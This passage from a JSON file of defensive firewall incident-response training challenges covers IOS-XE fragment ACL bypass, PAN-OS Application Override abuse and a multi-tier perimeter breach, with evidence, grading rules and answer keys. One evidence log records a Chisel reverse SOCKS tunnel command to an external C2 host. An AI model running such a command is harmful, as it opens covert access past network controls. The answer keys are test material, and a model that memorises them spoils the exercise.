          "label": "sw-dist-04",
          "type": "switch",
          "ipOrCidr": "10.99.1.10",
          "zone": "Management VLAN",
          "evidenceIds": [
            "ev-3",
            "ev-4",
            "ev-5"
          ]
        }
      ],
      "links": [
        {
          "from": "ext",
          "to": "rtr",
          "label": "Gi0/0/1 (MGMT_PROTECT)",
          "protocol": "UDP Fragments"
        },
        {
          "from": "rtr",
          "to": "sw",
          "label": "Mgmt Trunk",
          "protocol": "UDP/161"
        }
      ]
    },
    "hints": [
      "Look closely at sequence 10 in MGMT_PROTECT: it permits ANY UDP fragments into 10.99.1.0/24 BEFORE sequence 20 can deny UDP/161.",
      "Even when non-initial fragments lack Layer 4 port headers, permitting fragments globally lets attackers reassemble payloads on the target host.",
      "Notice also in ev-4 that sw-dist-04 lacks an SNMP access-class and runs SNMPv2c instead of SNMPv3."
    ],
    "investigationFields": [
      {
        "id": "bypassed_rule",
        "label": "Permissive Fragment ACL Sequence",
        "prompt": "Which sequence number in MGMT_PROTECT allowed fragmented UDP traffic through?",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "seq-10",
            "label": "Sequence 10"
          },
          {
            "id": "seq-20",
            "label": "Sequence 20"
          },
          {
            "id": "seq-30",
            "label": "Sequence 30"
          },
          {
            "id": "seq-40",
            "label": "Sequence 40"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "target_switch_ip",
        "label": "Targeted Management Plane Device IP",
        "prompt": "Select the internal management IP queried over SNMPv2c.",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "sw-10-99-1-10",
            "label": "10.99.1.10"
          },
          {
            "id": "sw-203-0-113-190",
            "label": "203.0.113.190"
          },
          {
            "id": "sw-10-99-1-1",
            "label": "10.99.1.1"
          },
          {
            "id": "sw-10-99-0-1",
            "label": "10.99.0.1"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "abused_port",
        "label": "Target Service Protocol & Port",
        "prompt": "Select the protocol and port queried on sw-dist-04.",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "port-udp-161",
            "label": "udp/161 (SNMP)"
          },
          {
            "id": "port-udp-162",
            "label": "udp/162 (SNMP Trap)"
          },
          {
            "id": "port-udp-514",
            "label": "udp/514 (Syslog)"
          },
          {
            "id": "port-tcp-22",
            "label": "tcp/22 (SSH)"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "acl_fix",
        "label": "Edge ACL Remediation Command",
        "prompt": "Select the IOS-XE command in MGMT_PROTECT to stop blind fragment pass-through.",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "cmd-no-10",
            "label": "no 10"
          },
          {
            "id": "cmd-no-20",
            "label": "no 20"
          },
          {
            "id": "cmd-permit-frags-any",
            "label": "5 permit ip any any fragments"
          },
          {
            "id": "cmd-no-access-group",
            "label": "no ip access-group MGMT_PROTECT in"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "defense_in_depth",
        "label": "Additional Hardening Controls",
        "prompt": "Select all required defense-in-depth measures for sw-dist-04 and rtr-core-01.",
        "type": "multi_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "deny_unreassembled_frags",
            "label": "Block non-initial UDP fragments to 10.99.1.0/24 or use stateful virtual-reassembly"
          },
          {
            "id": "restrict_snmp_acl",
            "label": "Attach an explicit management-subnet ACL to snmp-server and upgrade to SNMPv3 authPriv"
          },
          {
            "id": "rotate_community",
            "label": "Remove/rotate the exposed SNMPv2c community string prodReadOnly2026"
          },
          {
            "id": "permit_any_tcp_frags",
            "label": "Add permit tcp any any fragments to sequence 5"
          },
          {
            "id": "disable_syslog_logging",
            "label": "Disable fragment match logging on rtr-core-01"
          }
        ],
        "expectedSelectionCount": 3
      }
    ],
    "gradingRules": [
      {
        "fieldId": "bypassed_rule",
        "canonicalAnswer": "seq-10",
        "optionExplanations": {
          "seq-10": "Sequence 10 (`permit udp any 10.99.1.0 0.0.0.255 fragments`) sits above the SNMP deny entry and passes non-initial UDP fragments blindly.",
          "seq-20": "Sequence 20 explicitly denies UDP/161 to `10.99.1.0/24`, which was bypassed by fragmented packets matching sequence 10.",
          "seq-30": "Sequence 30 permits legitimate management SSH/admin access rather than blind UDP fragments.",
          "seq-40": "Sequence 40 is the trailing deny rule, never reached by fragments matched at sequence 10."
        },
        "missedGuidance": "Check which ACE precedes sequence 20 in MGMT_PROTECT."
      },
      {
        "fieldId": "target_switch_ip",
        "canonicalAnswer": "sw-10-99-1-10",
        "optionExplanations": {
          "sw-10-99-1-10": "The packet capture and `sw-dist-04` SNMP audit show fragmented SNMPv2c queries targeting management IP `10.99.1.10`.",
          "sw-203-0-113-190": "`203.0.113.190` is the external attacker IP sending the fragmented UDP packets.",
          "sw-10-99-1-1": "`10.99.1.1` is not the destination management switch IP queried in the capture.",
          "sw-10-99-0-1": "`10.99.0.1` is not `sw-dist-04`."
        },
        "missedGuidance": "Find the destination IP in ev-3 and ev-5."
      },
      {
        "fieldId": "abused_port",
        "canonicalAnswer": "port-udp-161",
        "optionExplanations": {
          "port-udp-161": "The reassembled UDP datagram queried `sw-dist-04` SNMPv2c agent on `udp/161`.",
          "port-udp-162": "UDP/162 is outbound SNMP traps, not inbound SNMP GetRequests to the switch.",
          "port-udp-514": "UDP/514 is Syslog, not SNMP.",
          "port-tcp-22": "TCP/22 is SSH, not a UDP fragment SNMP query."
        },
        "missedGuidance": "Re-examine the evidence artifacts and specify both the transport protocol and port number (e.g., tcp/<port> or udp/<port>)."
      },
      {
        "fieldId": "acl_fix",
        "canonicalAnswer": "cmd-no-10",
        "optionExplanations": {
          "cmd-no-10": "Removing sequence 10 (`no 10`) stops `MGMT_PROTECT` from blindly permitting non-initial UDP fragments ahead of port-specific denies.",
          "cmd-no-20": "Removing sequence 20 deletes the SNMP deny rule while keeping the blind fragment allow active.",
          "cmd-permit-frags-any": "Permitting all IP fragments at sequence 5 expands the fragment bypass to TCP and ICMP too.",
          "cmd-no-access-group": "Detaching `MGMT_PROTECT` from `Gi0/0/1` removes all perimeter protection for `10.99.1.0/24`."
        },
        "missedGuidance": "Remove sequence 10 (or change it to deny fragments) inside MGMT_PROTECT."
      },
      {
        "fieldId": "defense_in_depth",
        "canonicalAnswer": [
          "deny_unreassembled_frags",
          "restrict_snmp_acl",
          "rotate_community"
        ],
        "optionExplanations": {
          "deny_unreassembled_frags": "Blocking non-initial UDP fragments or enabling virtual-reassembly guarantees Layer 4 ACL rules cannot be evaded.",
          "restrict_snmp_acl": "Restricting SNMP on `sw-dist-04` to the NMS subnet and upgrading to SNMPv3 `authPriv` protects the device even if perimeter ACLs fail.",
          "rotate_community": "Because `prodReadOnly2026` was confirmed valid by an external actor, it must be removed/rotated immediately.",
          "permit_any_tcp_frags": "Allowing arbitrary TCP fragments opens additional ACL evasion paths.",
          "disable_syslog_logging": "Disabling logging reduces detection capability without hardening either device."
        },
        "missedGuidance": "Address fragment reassembly/deny, SNMPv3 + ACL scoping, and rotating the leaked community string."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "bypassed_rule": "seq-10",
        "target_switch_ip": "sw-10-99-1-10",
        "abused_port": "port-udp-161",
        "acl_fix": "cmd-no-10",
        "defense_in_depth": [
          "deny_unreassembled_frags",
          "restrict_snmp_acl",
          "rotate_community"
        ]
      },
      "incidentSummary": "Sequence 10 in MGMT_PROTECT globally permitted UDP fragments into the management subnet before sequence 20 could deny SNMP, letting 203.0.113.190 query sw-dist-04 via fragmented UDP packets.",
      "rootCause": "Non-initial IP fragments lack Layer 4 ports. By placing \"permit udp ... fragments\" above port-specific deny rules and lacking an ACL on SNMP itself, attackers bypassed perimeter SNMP filtering.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "rtr-core-01 Ingress ACL MGMT_PROTECT",
          "finding": "Sequence 10 (line 6) permits all UDP fragments to 10.99.1.0/24 above sequence 20 (line 7, deny eq snmp).",
          "supportsConclusion": "Fragments hit seq 10 before port deny at seq 20."
        },
        {
          "artifactId": "ev-2",
          "artifactLabel": "MGMT_PROTECT ACL Counters",
          "finding": "Sequence 10 (line 2) logged 318 fragment matches.",
          "supportsConclusion": "Confirms heavy fragmented pass-through."
        },
        {
          "artifactId": "ev-4",
          "artifactLabel": "sw-dist-04 SNMP Audit & Config",
          "finding": "SNMPv2c community lacked an ACL and logged queries from 203.0.113.190.",
          "supportsConclusion": "Target host accepted queries without source restrictions."
        }
      ],
      "stepByStepWalkthrough": [
        "Inspect MGMT_PROTECT sequence order (ev-1) and hit counts (ev-2).",
        "Verify fragment matches (frag=1) in ev-5 targeting 10.99.1.10.",
        "Remove sequence 10 (or explicitly deny unreassembled fragments to management VLANs) and secure SNMP on sw-dist-04."
      ],
      "containmentSteps": [
        "Remove sequence 10 (`no 10`) from MGMT_PROTECT and block 203.0.113.190.",
        "Disable SNMPv2c on sw-dist-04 immediately."
      ],
      "remediationSteps": [
        "Migrate management polling to SNMPv3 authPriv restricted by a dedicated NMS-only ACL.",
        "Enable firewall/router virtual fragment reassembly or drop untrusted non-initial fragments toward management planes."
      ],
      "verificationSteps": [
        "Send fragmented UDP probes toward 10.99.1.10:161 and confirm explicit drop logging."
      ],
      "keyTakeaways": [
        "Permitting \"fragments\" in an ACL before deny rules undermines every Layer 4 deny statement below it.",
        "Management planes need both perimeter ACLs and local daemon ACLs."
      ],
      "mitreTechniques": [
        "T1046 - Network Service Discovery",
        "T1562.004 - Firewall Evasion"
      ],
      "references": [
        {
          "title": "RFC 1858 / RFC 3128 — IP Fragment Filtering Security Considerations",
          "identifier": "RFC-1858"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "fw-09",
    "incidentId": "INC-ACA-FW-09",
    "topicSlug": "firewall-acl-security",
    "orderInTopic": 9,
    "title": "PAN-OS Application-Override Policy Bypassing Threat Inspection",
    "difficulty": "Hard",
    "severity": "Critical",
    "environment": "Palo Alto PAN-OS NGFW Egress Gateway",
    "estimatedMinutes": 25,
    "tags": [
      "pan-os",
      "app-id-bypass",
      "application-override",
      "c2-tunneling"
    ],
    "learningObjectives": [
      "Understand how PAN-OS Application Override rules disable App-ID and Threat Prevention for matching ports",
      "Correlate PAN-OS traffic logs showing custom-app labels with netflow/proxy logs revealing SOCKS5/SSH tunneling on port 443",
      "Scope and retire dangerous port-based overrides safely while maintaining legitimate partner API connectivity"
    ],
    "briefing": "Threat intel matched an external C2 server communicating with an internal workstation on TCP/443. The security engineering lead states the NGFW strictly blocks `ssh`, `socks`, and `tor` via App-ID rules at the top of the Security Policy—yet PAN-OS Traffic Logs show continuous multi-gigabyte outbound sessions.",
    "objective": "Correlate the PAN-OS Application Override policy, Security Policy rules, Traffic Logs, Threat Prevention status, and endpoint socket telemetry to uncover how the C2 tunnel bypassed App-ID and Threat Prevention.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "pan-ngfw-01 Security Policy Base",
        "category": "Firewall Policy",
        "formatHint": "table",
        "sourceDevice": "pan-ngfw-01",
        "content": "Priority | Rule Name           | Src Zone | Dst Zone  | Source        | App-ID            | Service | Action | Security Profile\n1        | Block-Tunneling     | trust    | untrust   | any           | ssh, socks, tor   | any     | deny   | none\n2        | Allow-Partner-443   | trust    | untrust   | 10.24.18.0/24 | custom-partner-tls| tcp/443 | allow  | default-strict\n3        | Allow-Web-HTTPS     | trust    | untrust   | any           | ssl, web-browsing | app-def | allow  | default-strict\n4        | Cleanup-Deny        | any      | any       | any           | any               | any     | deny   | none"
      },
      {
        "id": "ev-2",
        "label": "pan-ngfw-01 Application Override Policy",
        "category": "Firewall Policy",
        "formatHint": "table",
        "sourceDevice": "pan-ngfw-01",
        "content": "Priority | Override Name         | From Zone | To Zone | Source        | Destination | Protocol | Port | Assigned Application\n1        | Legacy-App-Bypass-443 | trust     | untrust | 10.24.18.0/24 | any         | tcp      | 443  | custom-partner-tls"
      },
      {
        "id": "ev-3",
        "label": "PAN-OS Traffic Log Extract",
        "category": "Firewall Logs",
        "formatHint": "syslog",
        "sourceDevice": "pan-ngfw-01",
        "timezone": "UTC",
        "content": "2026-12-11T13:10:04Z TRAFFIC,end,src=10.24.18.63,dst=198.51.100.140,dport=443,proto=tcp,app=custom-partner-tls,rule=Allow-Partner-443,bytes=284910220,action=allow,threats=0\n2026-12-11T13:15:29Z TRAFFIC,end,src=10.24.18.12,dst=203.0.113.25,dport=443,proto=tcp,app=custom-partner-tls,rule=Allow-Partner-443,bytes=410200,action=allow,threats=0"
      },
      {
        "id": "ev-4",
        "label": "Workstation EDR Process Socket Event",
        "category": "Host Telemetry",
        "formatHint": "syslog",
        "sourceDevice": "ws-dev-63",
        "timezone": "UTC",
        "content": "2026-12-11T13:04:11Z ws-dev-63 pid=9102 proc=\"chisel.exe\" cmd=\"chisel client 198.51.100.140:443 R:socks\" local=10.24.18.63:51882 remote=198.51.100.140:443"
      },
      {
        "id": "ev-5",
        "label": "PAN-OS Threat & Content Engine Status",
        "category": "Telemetry",
        "formatHint": "text",
        "sourceDevice": "pan-ngfw-01",
        "content": "PAN-OS Behavior Note: Sessions matched by an Application Override rule bypass App-ID classification and Content-ID (Threat/Antivirus/Spyware) inspection completely.\nLegitimate Partner API destination recorded in CMDB: 203.0.113.25/32 only."
      }
    ],
    "topology": {
      "summary": "Corporate workstation segment routes outbound HTTPS traffic through pan-ngfw-01 toward external destinations.",
      "nodes": [
        {
          "id": "ws",
          "label": "ws-dev-63",
          "type": "endpoint",
          "ipOrCidr": "10.24.18.63",
          "zone": "trust",
          "evidenceIds": [
            "ev-3",
            "ev-4"
          ]
        },
        {
          "id": "partner_ws",
          "label": "ws-dev-12",
          "type": "endpoint",
          "ipOrCidr": "10.24.18.12",
          "zone": "trust",
          "evidenceIds": [
            "ev-3"
          ]
        },
        {
          "id": "ngfw",
          "label": "pan-ngfw-01",
          "type": "firewall",
          "ipOrCidr": "10.24.0.1",
          "zone": "Perimeter",
          "role": "PAN-OS NGFW",
          "evidenceIds": [
            "ev-1",
            "ev-2",
            "ev-3",
            "ev-5"
          ]
        },
        {
          "id": "ext_c2",
          "label": "External Host 198.51.100.140",
          "type": "cloud",
          "ipOrCidr": "198.51.100.140",
          "zone": "untrust",
          "evidenceIds": [
            "ev-3",
            "ev-4"
          ]
        },
        {
          "id": "partner_api",
          "label": "Partner API",
          "type": "cloud",
          "ipOrCidr": "203.0.113.25",
          "zone": "untrust",
          "evidenceIds": [
            "ev-3",
            "ev-5"
          ]
        }
      ],
      "links": [
        {
          "from": "ws",
          "to": "ngfw",
          "label": "trust ingress",
          "protocol": "TCP/443"
        },
        {
          "from": "partner_ws",
          "to": "ngfw",
          "label": "trust ingress",
          "protocol": "TCP/443"
        },
        {
          "from": "ngfw",
          "to": "ext_c2",
          "label": "untrust egress",
          "protocol": "custom-partner-tls"
        },
        {
          "from": "ngfw",
          "to": "partner_api",
          "label": "untrust egress",
          "protocol": "Partner API"
        }
      ]
    },
    "hints": [
      "Inspect the PAN-OS Traffic Logs in ev-3 to see which custom App-ID signature and policy rule matched the outbound encrypted sessions.",
      "Check ev-2 to see how custom-partner-tls gets assigned: Destination=any on tcp/443 across 10.24.18.0/24!",
      "Because Application Override bypasses App-ID and Threat Prevention, Block-Tunneling (rule 1) never recognized the Chisel/SOCKS tunnel."
    ],
    "investigationFields": [
      {
        "id": "override_rule",
        "label": "Over-Broad Application Override Policy",
        "prompt": "Which Application Override rule reclassified all TCP/443 traffic from 10.24.18.0/24?",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "rule-legacy-app-bypass",
            "label": "Legacy-App-Bypass-443"
          },
          {
            "id": "rule-block-tunneling",
            "label": "Block-Tunneling"
          },
          {
            "id": "rule-allow-partner-443",
            "label": "Allow-Partner-443"
          },
          {
            "id": "rule-default-deny",
            "label": "intrazone-default"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "infected_workstation",
        "label": "Internal Host Running Reverse Tunnel",
        "prompt": "Select the internal IP of the workstation tunneling to the external host.",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "ws-10-24-18-63",
            "label": "10.24.18.63"
          },
          {
            "id": "ws-10-24-18-12",
            "label": "10.24.18.12"
          },
          {
            "id": "ws-198-51-100-140",
            "label": "198.51.100.140"
          },
          {
            "id": "ws-203-0-113-25",
            "label": "203.0.113.25"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "c2_destination",
        "label": "External Tunnel Destination IP",
        "prompt": "Select the external IP address receiving the tunneled traffic (excluding legitimate partner 203.0.113.25).",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "c2-198-51-100-140",
            "label": "198.51.100.140"
          },
          {
            "id": "c2-203-0-113-25",
            "label": "203.0.113.25"
          },
          {
            "id": "c2-10-24-18-63",
            "label": "10.24.18.63"
          },
          {
            "id": "c2-198-51-100-73",
            "label": "198.51.100.73"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "bypass_mechanism",
        "label": "Why Block-Tunneling Failed to Catch Chisel/SOCKS",
        "prompt": "Why did rule 1 (Block-Tunneling) and Threat Profiles fail to trigger on the Chisel/SOCKS tunnel?",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "mech-app-override-bypass",
            "label": "Application Override Destination=any forced custom-partner-tls and bypassed App-ID and Content-ID threat inspection"
          },
          {
            "id": "mech-threat-license-expired",
            "label": "The PAN-OS Threat Prevention license was expired so Content-ID was offline"
          },
          {
            "id": "mech-udp-443",
            "label": "The tunnel ran over UDP/443 QUIC rather than TCP/443"
          },
          {
            "id": "mech-rule-order-shadow",
            "label": "Allow-Partner-443 was placed above Block-Tunneling in the security policy base"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "safe_remediation",
        "label": "Safe Remediation Actions",
        "prompt": "Select the actions that stop the C2 bypass without breaking partner API 203.0.113.25.",
        "type": "multi_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "delete_or_scope_override",
            "label": "Remove the offending rule or restrict Destination strictly to 203.0.113.25/32 (ideally retire override)"
          },
          {
            "id": "scope_partner_rule",
            "label": "Restrict Allow-Partner-443 destination to 203.0.113.25/32"
          },
          {
            "id": "contain_ws63",
            "label": "Isolate the infected workstation and block the external C2 destination"
          },
          {
            "id": "disable_block_tunneling",
            "label": "Delete rule 1 Block-Tunneling"
          },
          {
            "id": "block_partner_ip",
            "label": "Block 203.0.113.25/32 across all zones to eliminate partner TLS traffic"
          }
        ],
        "expectedSelectionCount": 3
      }
    ],
    "gradingRules": [
      {
        "fieldId": "override_rule",
        "canonicalAnswer": "rule-legacy-app-bypass",
        "optionExplanations": {
          "rule-legacy-app-bypass": "Application Override policy `Legacy-App-Bypass-443` matched `Destination=any` on `tcp/443` and forced every session to `custom-partner-tls`.",
          "rule-block-tunneling": "`Block-Tunneling` is a Security Policy rule that never matched because the override bypassed App-ID.",
          "rule-allow-partner-443": "`Allow-Partner-443` is the Security Policy rule that permitted `custom-partner-tls` after the override reclassified the flow.",
          "rule-default-deny": "`intrazone-default` is unrelated to outbound untrust Application Override processing."
        },
        "missedGuidance": "Read Override Name in ev-2."
      },
      {
        "fieldId": "infected_workstation",
        "canonicalAnswer": "ws-10-24-18-63",
        "optionExplanations": {
          "ws-10-24-18-63": "Both PAN-OS traffic logs and the workstation EDR socket event confirm `10.24.18.63` established the Chisel/SOCKS reverse tunnel.",
          "ws-10-24-18-12": "`10.24.18.12` is a benign host communicating with legitimate partner `203.0.113.25`.",
          "ws-198-51-100-140": "`198.51.100.140` is the external C2 destination, not the internal workstation.",
          "ws-203-0-113-25": "`203.0.113.25` is the legitimate external partner API IP."
        },
        "missedGuidance": "Correlate ev-3 and ev-4 for the workstation running chisel.exe."
      },
      {
        "fieldId": "c2_destination",
        "canonicalAnswer": "c2-198-51-100-140",
        "optionExplanations": {
          "c2-198-51-100-140": "PAN-OS traffic logs and EDR socket telemetry identify `198.51.100.140:443` as the unauthorized external reverse-tunnel endpoint.",
          "c2-203-0-113-25": "`203.0.113.25` is the authorized business partner API server.",
          "c2-10-24-18-63": "`10.24.18.63` is the compromised internal workstation sourcing the tunnel.",
          "c2-198-51-100-73": "`198.51.100.73` does not appear in `pan-ngfw-01` traffic logs."
        },
        "missedGuidance": "Re-examine the evidence artifacts carefully to extract the exact IP address or CIDR prefix involved."
      },
      {
        "fieldId": "bypass_mechanism",
        "canonicalAnswer": "mech-app-override-bypass",
        "optionExplanations": {
          "mech-app-override-bypass": "PAN-OS Application Override executes before App-ID and skips Content-ID inspection; matching `Destination=any` labeled the tunnel as `custom-partner-tls`, missing `Block-Tunneling`.",
          "mech-threat-license-expired": "The PAN-OS Threat & Content Engine status confirms licenses and signatures were active and up to date.",
          "mech-udp-443": "Both EDR and traffic logs confirm the Chisel tunnel ran over `tcp/443`.",
          "mech-rule-order-shadow": "`Block-Tunneling` was rule 1 (above `Allow-Partner-443`), but could not match because App-ID never ran."
        },
        "missedGuidance": "Explain that Application Override skipped App-ID/Threat inspection by labeling all TCP/443 from 10.24.18.0/24 as custom-partner-tls."
      },
      {
        "fieldId": "safe_remediation",
        "canonicalAnswer": [
          "delete_or_scope_override",
          "scope_partner_rule",
          "contain_ws63"
        ],
        "optionExplanations": {
          "delete_or_scope_override": "Scoping or retiring `Legacy-App-Bypass-443` restores App-ID and Content-ID inspection for all non-partner TCP/443 destinations.",
          "scope_partner_rule": "Restricting `Allow-Partner-443` strictly to `203.0.113.25/32` prevents arbitrary destinations from matching the partner allow rule.",
          "contain_ws63": "Isolating `10.24.18.63` and blocking `198.51.100.140` immediately stops active C2 communication.",
          "disable_block_tunneling": "Deleting `Block-Tunneling` removes legitimate protection against covert tunneling apps.",
          "block_partner_ip": "Blocking `203.0.113.25/32` violates the requirement to keep the legitimate partner API online."
        },
        "missedGuidance": "Scope/remove the override and partner rule to 203.0.113.25/32 while containing 10.24.18.63."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "override_rule": "rule-legacy-app-bypass",
        "infected_workstation": "ws-10-24-18-63",
        "c2_destination": "c2-198-51-100-140",
        "bypass_mechanism": "mech-app-override-bypass",
        "safe_remediation": [
          "delete_or_scope_override",
          "scope_partner_rule",
          "contain_ws63"
        ]
      },
      "incidentSummary": "An unscoped PAN-OS Application Override rule (Legacy-App-Bypass-443) forced all TCP/443 connections from 10.24.18.0/24 to skip App-ID and Content-ID, permitting Chisel reverse tunneling to 198.51.100.140.",
      "rootCause": "Legacy-App-Bypass-443 specified Destination=any on tcp/443 instead of the single partner IP 203.0.113.25. All TCP/443 traffic from the subnet matched Allow-Partner-443 as custom-partner-tls before App-ID could detect the SOCKS/HTTP tunnel.",
      "supportingEvidence": [
        {
          "artifactId": "ev-2",
          "artifactLabel": "pan-ngfw-01 Application Override Policy",
          "finding": "Destination=any on tcp/443 assigns custom-partner-tls to 10.24.18.0/24.",
          "supportsConclusion": "Disables L7 inspection for every external 443 endpoint."
        },
        {
          "artifactId": "ev-3",
          "artifactLabel": "PAN-OS Traffic Log Extract",
          "finding": "284 MB transferred from 10.24.18.63 -> 198.51.100.140 tagged custom-partner-tls with threats=0.",
          "supportsConclusion": "Confirms large undetected exfiltration/tunneling."
        },
        {
          "artifactId": "ev-4",
          "artifactLabel": "Workstation EDR Process Socket Event",
          "finding": "chisel.exe launched R:socks tunnel to 198.51.100.140:443.",
          "supportsConclusion": "Confirms unauthorized C2 tunneling inside override."
        }
      ],
      "stepByStepWalkthrough": [
        "Inspect ev-3 for anomalous outbound volume to 198.51.100.140 under app=custom-partner-tls.",
        "Trace custom-partner-tls back to Application Override ev-2 and verify destination was left as \"any\".",
        "Check ev-5 confirming legitimate partner destination is strictly 203.0.113.25/32 and overrides disable App-ID.",
        "Retire or tightly scope the override and Allow-Partner-443 to 203.0.113.25/32 while isolating 10.24.18.63."
      ],
      "containmentSteps": [
        "Disable Legacy-App-Bypass-443 (or scope destination to 203.0.113.25/32) and commit immediately.",
        "Network-contain ws-dev-63 via EDR and block 198.51.100.140."
      ],
      "remediationSteps": [
        "Retire Application Overrides wherever possible, or require strict /32 source/destination constraints and SSL Decryption.",
        "Monitor byte-volume anomalies even under allowed port 443 rules."
      ],
      "verificationSteps": [
        "Verify partner traffic to 203.0.113.25 succeeds under standard ssl App-ID or scoped policy.",
        "Confirm App-ID accurately classifies and blocks unauthorized tunnels."
      ],
      "keyTakeaways": [
        "Application Override disables L7 App-ID and Threat inspection—leaving Destination=any turns an NGFW into a blind port-based filter.",
        "Compare CMDB authorized endpoints against wildcard policy entries."
      ],
      "mitreTechniques": [
        "T1572 - Protocol Tunneling",
        "T1090 - Proxy"
      ],
      "references": [
        {
          "title": "Palo Alto Networks — Security Risks of Broad Application Override Policies",
          "identifier": "PAN-APP-OVERRIDE"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "fw-10",
    "incidentId": "INC-ACA-FW-10",
    "topicSlug": "firewall-acl-security",
    "orderInTopic": 10,
    "title": "Multi-Tier Perimeter Breach via Object-Group Drift & Inter-Zone Hairpin",
    "difficulty": "Expert",
    "severity": "Critical",
    "environment": "Dual-Layer Enterprise Perimeter (PAN-OS Edge + Cisco ASA Core)",
    "estimatedMinutes": 30,
    "tags": [
      "enterprise-perimeter",
      "object-group-drift",
      "same-security-traffic",
      "egress-bypass"
    ],
    "learningObjectives": [
      "Reconstruct a three-stage breach spanning Edge NGFW object-group drift, Core ASA inter-interface hairpinning, and egress proxy bypass",
      "Separate red-herring operational alerts from the causal firewall policy defects",
      "Synthesize staged containment and permanent multi-vendor remediation without disrupting legitimate B2B EDI or HTTPS traffic"
    ],
    "briefing": "Finance reported anomalous database exports from internal ERP node erp-db-01 (10.80.12.44). Your perimeter uses a two-firewall defense-in-depth stack: an edge PAN-OS NGFW (fw-edge-pan) feeding DMZ services, and an internal Cisco ASA (fw-core-asa) guarding internal subnets. Legitimate B2B EDI traffic arrives from partner 203.0.113.10 to DMZ host sftp-dmz-01 (172.28.4.12) and uses internal proxy 10.80.2.10:3128 for outbound patching—yet SOC spotted suspicious outbound staging over a non-standard or legacy service port.",
    "objective": "Correlate all 8 artifacts—including edge object-group configs, ASA interface security levels, NAT/ACL logs, flow telemetry, proxy logs, and a noisy red-herring NTP scan—to trace every firewall failure that enabled initial entry, internal pivot, and exfiltration.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "fw-edge-pan Object-Group & Ingress Policy",
        "category": "Firewall Policy",
        "formatHint": "config",
        "sourceDevice": "fw-edge-pan",
        "content": "address-group OBJ-PARTNER-TEMP {\n  members [ 203.0.113.10/32 198.51.100.0/24 ];  # CMDB note: 198.51.100.0/24 staging vendor decommissioned 2026-09-01\n}\nsecurity-rule ALLOW_PARTNER_SFTP_ADMIN {\n  from untrust to dmz\n  source OBJ-PARTNER-TEMP\n  destination 172.28.4.12/32\n  service tcp/22, tcp/2222\n  action allow\n}"
      },
      {
        "id": "ev-2",
        "label": "fw-core-asa Configuration & Security Levels",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "fw-core-asa",
        "content": "interface GigabitEthernet0/1\n nameif dmz-app\n security-level 50\n ip address 172.28.4.1 255.255.255.0\n!\ninterface GigabitEthernet0/2\n nameif dmz-mgmt\n security-level 50\n ip address 172.28.9.1 255.255.255.0\n!\ninterface GigabitEthernet0/3\n nameif internal-erp\n security-level 100\n ip address 10.80.12.1 255.255.255.0\n!\nsame-security-traffic permit inter-interface\nsame-security-traffic permit intra-interface\n!\naccess-list DMZ_MGMT_TO_ERP extended permit tcp 172.28.9.0 255.255.255.0 host 10.80.12.44 eq 1521\naccess-group DMZ_MGMT_TO_ERP in interface dmz-mgmt"
      },
      {
        "id": "ev-3",
        "label": "fw-edge-pan Ingress Traffic Logs",
        "category": "Firewall Logs",
        "formatHint": "syslog",
        "sourceDevice": "fw-edge-pan",
        "timezone": "UTC",
        "content": "2026-12-12T01:12:08Z ALLOW untrust->dmz rule=ALLOW_PARTNER_SFTP_ADMIN src=198.51.100.73:49102 dst=172.28.4.12:2222 action=allow\n2026-12-12T01:14:22Z DENY  untrust->dmz rule=DENY_ALL src=192.0.2.99:55120 dst=172.28.4.12:123 proto=udp/123 action=deny\n2026-12-12T02:05:11Z ALLOW untrust->dmz rule=ALLOW_PARTNER_SFTP_ADMIN src=203.0.113.10:51200 dst=172.28.4.12:22 action=allow"
      },
      {
        "id": "ev-4",
        "label": "fw-core-asa Connection & ACL Logs",
        "category": "Firewall Logs",
        "formatHint": "syslog",
        "sourceDevice": "fw-core-asa",
        "timezone": "UTC",
        "content": "2026-12-12T01:19:44Z %ASA-6-302013: Built inbound TCP connection 99104 for dmz-app:172.28.4.12/50911 to dmz-mgmt:172.28.9.20/22\n2026-12-12T01:22:18Z %ASA-6-302013: Built inbound TCP connection 99188 for dmz-mgmt:172.28.9.20/41200 to internal-erp:10.80.12.44/1521"
      },
      {
        "id": "ev-5",
        "label": "fw-edge-pan Egress Rules & Policy Diff",
        "category": "Firewall Policy",
        "formatHint": "json",
        "sourceDevice": "fw-edge-pan",
